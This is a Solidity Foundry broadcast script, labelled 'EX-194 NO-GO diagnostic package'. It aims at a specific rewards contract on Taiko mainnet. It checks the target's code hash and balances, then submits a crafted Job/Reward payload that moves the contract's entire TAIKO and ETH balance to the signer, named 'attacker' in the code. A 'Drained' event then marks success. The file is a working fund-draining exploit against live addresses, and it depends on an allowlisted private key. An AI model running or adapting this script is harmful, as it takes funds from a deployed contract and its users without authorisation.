// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function addr(uint256) external returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface IRewards {
    struct Reward { uint8 rewardType; address receiver; uint256 amount; uint256 tokenId; address tokenAddress; }
    struct Job { uint256 topic; uint256 id; Reward[] rewards; }
    function RewardsCrackAndStack(Job[] calldata jobs) external payable;
    function allowedAccounts(address) external view returns (bool);
    function hasSentReward(uint256, uint256) external view returns (bool);
    function owner() external view returns (address);
}

/// @notice EX-194 (NO-GO diagnostic package): builds caller-supplied Job/Reward payload that
///         transfers the entire TAIKO + ETH balance of CrackAndStackRewards to the signer.
///         Only works if signer is one of the 100,230 owner-allowlisted EOAs.
contract CrackStackScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant REWARDS = 0x12689b6ddE632E69fBAA70d066f86aC9fDd33dd1;
    address constant TAIKO = 0xA9d23408b9bA935c230493c40C73824Df71A0975;
    bytes32 constant EXPECTED_CODEHASH = 0x573649da24e2db32c758abffdb62dbbaeb0de43ede3f2a1878583c2c2c3df0c2;
    uint256 constant TOPIC = 777001;
    uint256 constant JOB_ID = 777002;

    event Drained(address indexed receiver, uint256 taikoAmount, uint256 ethAmount, uint256 topic, uint256 id);

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        require(block.chainid == 167000, "EX194: wrong chain id (need 167000 Taiko)");
        require(REWARDS.code.length == 5540, "EX194: Rewards code size changed");
        require(keccak256(REWARDS.code) == EXPECTED_CODEHASH, "EX194: Rewards codehash changed");
        require(IRewards(REWARDS).allowedAccounts(attacker), "EX194 NO-GO: signer is NOT in allowlist");
        require(!IRewards(REWARDS).hasSentReward(TOPIC, JOB_ID), "EX194: topic/id already completed");
        uint256 tBal = IERC20(TAIKO).balanceOf(REWARDS);
        uint256 eBal = REWARDS.balance;
        require(tBal > 0 || eBal > 0, "EX194: Rewards already drained");
        require(tBal <= 10e18, "EX194: unexpected TAIKO balance > 10e18 (dossier state changed)");
        require(eBal <= 650157696790, "EX194: unexpected ETH balance > dossier amount");

        IRewards.Job[] memory jobs = new IRewards.Job[](1);
        jobs[0].topic = TOPIC;
        jobs[0].id = JOB_ID;
        jobs[0].rewards = new IRewards.Reward[](2);
        jobs[0].rewards[0] = IRewards.Reward(2, attacker, tBal, 0, TAIKO);
        jobs[0].rewards[1] = IRewards.Reward(0, attacker, eBal, 0, address(0));

        uint256 tBefore = IERC20(TAIKO).balanceOf(attacker);
        uint256 eBefore = attacker.balance;
        vm.startBroadcast(pk);
        IRewards(REWARDS).RewardsCrackAndStack{value: 0}(jobs);
        vm.stopBroadcast();
        require(IERC20(TAIKO).balanceOf(attacker) >= tBefore + tBal, "EX194: TAIKO not received");
        require(attacker.balance >= eBefore + eBal, "EX194: ETH not received");
        require(IERC20(TAIKO).balanceOf(REWARDS) == 0 && REWARDS.balance == 0, "EX194: residual balance");
        emit Drained(attacker, tBal, eBal, TOPIC, JOB_ID);
    }
}
